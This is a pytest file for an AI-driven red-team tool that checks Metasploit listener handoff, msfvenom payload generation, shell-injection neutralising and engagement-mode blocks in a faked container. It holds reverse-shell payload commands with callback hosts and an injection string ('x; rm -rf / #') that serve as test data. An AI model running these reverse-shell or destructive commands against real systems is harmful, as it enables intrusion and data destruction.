"""MSF session handoff and the msfvenom payload helper (issue #199): the listener-mode
resource script, msfvenom argv safety and allow-lists, engagement gates for both tools,
shell-arrival reporting and that a plain msf_run is unchanged. Container/listener faked."""

import json

from redcell_core.config import settings
from redcell_core.db import session_scope
from redcell_core.engine.engagement import FULL, NO_EXPLOIT, READ_ONLY, EngagementMode, clear_run_mode
from redcell_core.engine.msf import (
    build_msf_listener_run,
    build_msf_run,
    build_msfvenom_command,
    default_listener_payload,
    parse_msfvenom_meta,
    payload_output_path,
    reject_msfvenom_payload,
    reject_run_payload,
    valid_msf_token,
    valid_msfvenom_format,
)
from redcell_core.engine.runner import LiveRunner, _decision_outcome
from redcell_core.repositories import ids
from redcell_core.repositories import listeners as listeners_repo
from redcell_core.repositories import sessions as sessions_repo
from redcell_core.repositories import shells as shells_repo

_INJECTION = "x; rm -rf / #"


class _Res:
    def __init__(self, output: str) -> None:
        self.output = output
        self.exit_code = 0


class FakeBackend:
    kind = "local-docker"

    def __init__(self, output: str = "") -> None:
        self.commands: list[str] = []
        self.output = output

    async def run(self, cmd: str, **kw):
        self.commands.append(cmd)
        return _Res(self.output)


# ---- pure builders / validators ----

def test_build_msf_listener_run_wires_payload_handler_and_callback():
    cmd = build_msf_listener_run("exploit/multi/http/x", {"RHOSTS": "10.0.0.5"},
                                 "cmd/unix/reverse_bash", "198.51.100.7", 4444)
    assert cmd.startswith("msfconsole -q -x ")
    assert "set RHOSTS 10.0.0.5" in cmd
    assert "set PAYLOAD cmd/unix/reverse_bash" in cmd
    assert "set LHOST 198.51.100.7" in cmd
    assert "set LPORT 4444" in cmd
    assert "set DisablePayloadHandler true" in cmd
    # PAYLOAD must be set before its LHOST/LPORT options.
    assert cmd.index("set PAYLOAD") < cmd.index("set LHOST") < cmd.index("set LPORT")


def test_listener_run_overrides_caller_payload_and_lhost():
    cmd = build_msf_listener_run("exploit/x", {"PAYLOAD": "evil", "LHOST": "127.0.0.1", "LPORT": "1"},
                                 "generic/shell_reverse_tcp", "203.0.113.1", 5555)
    assert "set PAYLOAD evil" not in cmd and "set LHOST 127.0.0.1" not in cmd
    assert "set PAYLOAD generic/shell_reverse_tcp" in cmd and "set LHOST 203.0.113.1" in cmd


def test_plain_msf_run_unchanged():
    cmd = build_msf_run("auxiliary/scanner/http/http_version", {"RHOSTS": "10.0.0.5"})
    assert "PAYLOAD" not in cmd and "LHOST" not in cmd and "DisablePayloadHandler" not in cmd


def test_default_listener_payload_by_platform():
    assert default_listener_payload("exploit/windows/smb/ms17_010") == "generic/shell_reverse_tcp"
    assert default_listener_payload("exploit/multi/http/x") == "cmd/unix/reverse_bash"


def test_reject_run_payload():
    assert reject_run_payload("cmd/unix/reverse_bash") is None
    assert "meterpreter" in reject_run_payload("linux/x64/meterpreter/reverse_tcp").lower()
    assert "bind" in reject_run_payload("linux/x64/shell_bind_tcp").lower()
    assert reject_run_payload(_INJECTION) == "invalid payload path"
    assert reject_run_payload("") is not None


def test_reject_msfvenom_payload_allow_list_and_families():
    assert reject_msfvenom_payload("linux/x64/shell_reverse_tcp") is None
    assert reject_msfvenom_payload("cmd/unix/reverse_bash") is None
    assert "meterpreter" in reject_msfvenom_payload("windows/meterpreter/reverse_tcp").lower()
    assert "bind" in reject_msfvenom_payload("windows/shell_bind_tcp").lower()
    assert "allow-list" in reject_msfvenom_payload("linux/x64/exec")
    assert "allow-list" in reject_msfvenom_payload(_INJECTION)


def test_format_and_token_validation_reject_injection():
    assert valid_msfvenom_format("elf") and valid_msfvenom_format("exe") and valid_msfvenom_format("php")
    assert not valid_msfvenom_format("elf; rm -rf /")
    assert not valid_msfvenom_format("")
    assert valid_msf_token("x86/shikata_ga_nai") and valid_msf_token("x64")
    for bad in (_INJECTION, "a b", "$(id)", "../x", "-e", ""):
        assert not valid_msf_token(bad)


def test_build_msfvenom_command_structure_with_safe_values():
    cmd = build_msfvenom_command("cmd/unix/reverse_bash", "elf", "198.51.100.7", "4444",
                                 "/root/payloads/p.elf", encoder="x86/shikata_ga_nai", arch="x64")
    assert cmd.startswith("mkdir -p /root/payloads && msfvenom ")
    assert "-p cmd/unix/reverse_bash" in cmd and "LHOST=198.51.100.7" in cmd and "LPORT=4444" in cmd
    assert "-e x86/shikata_ga_nai" in cmd and "-a x64" in cmd
    assert "-f elf" in cmd and "-o /root/payloads/p.elf" in cmd
    assert "REDCELL_PAYLOAD_META" in cmd and "sha256sum /root/payloads/p.elf" in cmd


def test_build_msfvenom_command_neutralizes_injection_in_every_field():
    cmd = build_msfvenom_command(_INJECTION, _INJECTION, _INJECTION, _INJECTION,
                                 "/root/payloads/p", encoder=_INJECTION, arch=_INJECTION)
    # payload, format, lhost, lport, encoder and arch each carry the injection: all six
    # land inside a single-quoted argv token, so none breaks out into the shell.
    assert cmd.count("rm -rf") == 6
    assert cmd.count("; rm -rf / #'") == 6


def test_build_msfvenom_command_omits_optional_flags():
    cmd = build_msfvenom_command("php/reverse_php", "php", "10.0.0.1", 9001, "/root/payloads/p.php")
    assert "-e " not in cmd and "-a " not in cmd
    assert "LPORT=9001" in cmd


def test_parse_msfvenom_meta():
    sha = "a" * 64
    out = f"msfvenom chatter\nREDCELL_PAYLOAD_META\n{sha}  /root/payloads/p.elf\n512\n"
    assert parse_msfvenom_meta(out) == (sha, 512)
    assert parse_msfvenom_meta("nothing useful") == (None, None)


def test_payload_output_path_is_safe():
    name, path = payload_output_path("cmd/unix/reverse_bash", "elf", 4444)
    assert name == "cmd_unix_reverse_bash_4444.elf"
    assert path == "/root/payloads/cmd_unix_reverse_bash_4444.elf"
    _, p2 = payload_output_path("php/reverse_php", "php", 8080)
    assert p2.endswith("/php_reverse_php_8080.php")


# ---- engagement gates (pure) ----

def _runner(mode: str = FULL) -> LiveRunner:
    r = LiveRunner(object(), ids.new_id("run-msf"))
    if mode != FULL:
        r._apply_engagement(EngagementMode(mode, "limit", "run instruction"))
    return r


def test_msf_engagement_block_matrix():
    full = _runner(FULL)
    assert full._msf_engagement_block("msf_payload", {"payload": "cmd/unix/reverse_bash"}) is None
    assert full._msf_engagement_block("msf_run", {"module": "exploit/x", "use_listener": True}) is None
    for mode in (READ_ONLY, NO_EXPLOIT):
        r = _runner(mode)
        assert "msfvenom" in r._msf_engagement_block("msf_payload", {"payload": "cmd/unix/reverse_bash"})
        # a plain auxiliary module in listener mode is still exploitation here
        assert "handoff" in r._msf_engagement_block(
            "msf_run", {"module": "auxiliary/scanner/http/http_version", "listener_port": 4444})
        # an exploit module blocks on the existing module gate
        assert r._msf_engagement_block("msf_run", {"module": "exploit/multi/http/x"})
        # a plain auxiliary scan without listener is allowed
        assert r._msf_engagement_block("msf_run", {"module": "auxiliary/scanner/http/http_version"}) is None
        clear_run_mode(r.run_id)


# ---- DB-backed runner paths ----

async def _session() -> str:
    async with session_scope() as s:
        ses = await sessions_repo.create(s, {"name": "msf", "client": "C", "scope": [], "targets": []})
        return ses.id


async def _listener(sid: str, port: int) -> str:
    async with session_scope() as s:
        lst = await listeners_repo.create(s, {"session_id": sid, "kind": "tcp",
                                              "bind": f"0.0.0.0:{port}", "status": "listening",
                                              "sessions_count": 0})
        return lst.id


def _toolset_runner(sid: str, output: str = "") -> LiveRunner:
    r = LiveRunner(object(), ids.new_id("run-msf"))
    r.session_id = sid
    r.backend = FakeBackend(output)
    return r


async def test_open_listener_target_derives_local_lhost():
    sid = await _session()
    await _listener(sid, 4455)
    r = _toolset_runner(sid)
    target = await r._open_listener_target(4455)
    assert target is not None
    lhost, lport, _, bind_port = target
    assert lhost == settings.callback_host and lport == "4455" and bind_port == 4455
    assert await r._open_listener_target(9999) is None  # no listener on that port


async def test_open_listener_target_prefers_published_callback():
    sid = await _session()
    await _listener(sid, 4456)
    r = _toolset_runner(sid)
    r._listener_callbacks[4456] = {"callback": "0.tcp.ngrok.io:17890", "status": "listening"}
    lhost, lport, _, _ = await r._open_listener_target(4456)
    assert lhost == "0.tcp.ngrok.io" and lport == "17890"


async def test_run_msf_run_without_open_listener_tells_operator():
    sid = await _session()
    r = _toolset_runner(sid, "ran")
    out = await r._run_msf_run({"module": "exploit/multi/http/x", "use_listener": True})
    assert "error" in out and "start_listener" in out["error"]
    assert r.backend.commands == []  # nothing ran without a listener


async def test_run_msf_run_listener_mode_reports_caught_shell(monkeypatch):
    sid = await _session()
    await _listener(sid, 4444)
    r = _toolset_runner(sid)

    async def fake_exec(cmd, on_output=None):
        r.backend.commands.append(cmd)
        async with session_scope() as s:
            await shells_repo.create(s, {"session_id": sid, "kind": "reverse",
                                         "label": "revsh 10.0.0.9:5000", "status": "running",
                                         "host": "10.0.0.9", "remote_addr": "10.0.0.9:5000", "pty": True})
        return _Res("module completed")

    monkeypatch.setattr(r, "_exec", fake_exec)
    out = await r._run_msf_run({"module": "exploit/multi/http/x", "use_listener": True,
                                "listener_port": 4444, "options": {"RHOSTS": "10.0.0.5"}})
    assert out["ok"] and out["shellArrived"] is True and out["shellId"]
    assert out["payload"] == "cmd/unix/reverse_bash"
    assert out["lhost"] == settings.callback_host and out["lport"] == "4444"
    ran = r.backend.commands[0]
    assert "set PAYLOAD cmd/unix/reverse_bash" in ran and "set LPORT 4444" in ran
    assert "set DisablePayloadHandler true" in ran


async def test_run_msf_run_listener_mode_reports_no_shell(monkeypatch):
    sid = await _session()
    await _listener(sid, 4444)
    r = _toolset_runner(sid, "module completed, no session")

    async def fast(before, **kw):
        return None

    monkeypatch.setattr(r, "_await_new_shell", fast)
    out = await r._run_msf_run({"module": "exploit/multi/http/x", "listener_port": 4444,
                                "payload": "generic/shell_reverse_tcp"})
    assert out["ok"] and out["shellArrived"] is False and "shellId" not in out
    assert "no shell arrived" in out["note"]
    assert "set PAYLOAD generic/shell_reverse_tcp" in r.backend.commands[0]


async def test_run_msf_payload_generates_and_reports():
    sid = await _session()
    await _listener(sid, 4444)
    sha = "b" * 64
    out_text = f"Saved\nREDCELL_PAYLOAD_META\n{sha}  /root/payloads/x\n2048\n"
    r = _toolset_runner(sid, out_text)
    out = await r._run_msf_payload({"payload": "linux/x64/shell_reverse_tcp", "format": "elf",
                                    "listener_port": 4444})
    assert out["ok"] and out["sha256"] == sha and out["size"] == 2048
    assert out["path"] == "/root/payloads/linux_x64_shell_reverse_tcp_4444.elf"
    assert out["lhost"] == settings.callback_host and out["lport"] == "4444"
    cmd = r.backend.commands[0]
    assert cmd.startswith("mkdir -p /root/payloads && msfvenom ")
    assert "-p linux/x64/shell_reverse_tcp" in cmd and "-f elf" in cmd


async def test_run_msf_payload_rejections():
    sid = await _session()
    r = _toolset_runner(sid, "")
    assert "meterpreter" in (await r._run_msf_payload(
        {"payload": "linux/x64/meterpreter/reverse_tcp", "format": "elf"}))["error"].lower()
    assert "bind" in (await r._run_msf_payload(
        {"payload": "linux/x64/shell_bind_tcp", "format": "elf"}))["error"].lower()
    assert "format" in (await r._run_msf_payload(
        {"payload": "cmd/unix/reverse_bash", "format": "elf; rm"}))["error"]
    assert "encoder" in (await r._run_msf_payload(
        {"payload": "cmd/unix/reverse_bash", "format": "elf", "encoder": "a; b"}))["error"]
    assert r.backend.commands == []  # rejected before anything ran


async def test_run_msf_payload_without_listener():
    sid = await _session()
    r = _toolset_runner(sid, "")
    out = await r._run_msf_payload({"payload": "cmd/unix/reverse_bash", "format": "sh"})
    assert "error" in out and "start_listener" in out["error"]


# ---- executor dispatch records the block for both tools ----

def _record_decisions(monkeypatch, r: LiveRunner):
    closed: list[dict] = []

    async def fake_open(agent, tool, args, **kw):
        return f"dec-{tool}-{len(closed)}"

    async def fake_close(decision_id, result, *, outcome=None):
        closed.append({"id": decision_id, "result": result, "outcome": outcome or _decision_outcome(result)})

    monkeypatch.setattr(r, "_decision_open", fake_open)
    monkeypatch.setattr(r, "_decision_close", fake_close)
    return closed


def _drive(monkeypatch, r: LiveRunner, calls: list[dict]):
    replies = [{"content": "", "tool_calls": calls + [
        {"id": "rep", "name": "report", "arguments": json.dumps({"summary": "done"})}]}]

    async def fake_complete(messages, tools, source="orchestrator"):
        return replies.pop(0)

    async def noop(*a, **k):
        return None

    async def not_stopped():
        return False

    async def empty():
        return ""

    monkeypatch.setattr(r, "_complete", fake_complete)
    monkeypatch.setattr(r, "_gate", noop)
    monkeypatch.setattr(r, "_event", noop)
    monkeypatch.setattr(r, "_stopped", not_stopped)
    monkeypatch.setattr(r, "_available_tools", empty)
    monkeypatch.setattr(r, "_delegate_context", empty)


async def test_executor_blocks_both_msf_tools_in_restricted_mode(monkeypatch):
    r = _runner(NO_EXPLOIT)
    closed = _record_decisions(monkeypatch, r)

    async def fake_toolset(name, args):
        raise AssertionError("a blocked Metasploit tool reached the backend")

    monkeypatch.setattr(r, "_dispatch_toolset", fake_toolset)
    _drive(monkeypatch, r, [
        {"id": "c1", "name": "msf_payload",
         "arguments": json.dumps({"payload": "cmd/unix/reverse_bash", "format": "elf"})},
        {"id": "c2", "name": "msf_run",
         "arguments": json.dumps({"module": "auxiliary/scanner/http/http_version", "listener_port": 4444})},
    ])
    await r._delegate("web", "metasploit the box")
    blocked = [c for c in closed if c["outcome"] == "blocked"]
    assert len(blocked) == 2
    assert all(str(c["result"]).startswith("blocked by the operator's engagement mode (no_exploit)")
               for c in blocked)
    assert r._blocked_actions == 2
    clear_run_mode(r.run_id)


def test_missing_metasploit_is_reported_plainly():
    from types import SimpleNamespace

    from redcell_core.engine.run.toolset import ToolsetMixin

    res = SimpleNamespace(output="bash: line 1: msfvenom: command not found")
    assert "not installed" in ToolsetMixin._msf_missing(res)["error"]
    dash = SimpleNamespace(output="sh: 1: msfconsole: not found", exit_code=127)
    assert "not installed" in ToolsetMixin._msf_missing(dash)["error"]
    dash_no_code = SimpleNamespace(output="sh: 1: msfvenom: not found")
    assert "not installed" in ToolsetMixin._msf_missing(dash_no_code)["error"]
    code_only = SimpleNamespace(output="", exit_code=127)
    assert "not installed" in ToolsetMixin._msf_missing(code_only)["error"]
    assert ToolsetMixin._msf_missing(SimpleNamespace(output="Payload size: 74 bytes")) is None
    assert ToolsetMixin._msf_missing(
        SimpleNamespace(output="some helper: not found", exit_code=1)
    ) is None
    ran = SimpleNamespace(output="Metasploit tip: start commands with msfconsole -x\n[-] /admin: 404 not found", exit_code=0)
    assert ToolsetMixin._msf_missing(ran) is None
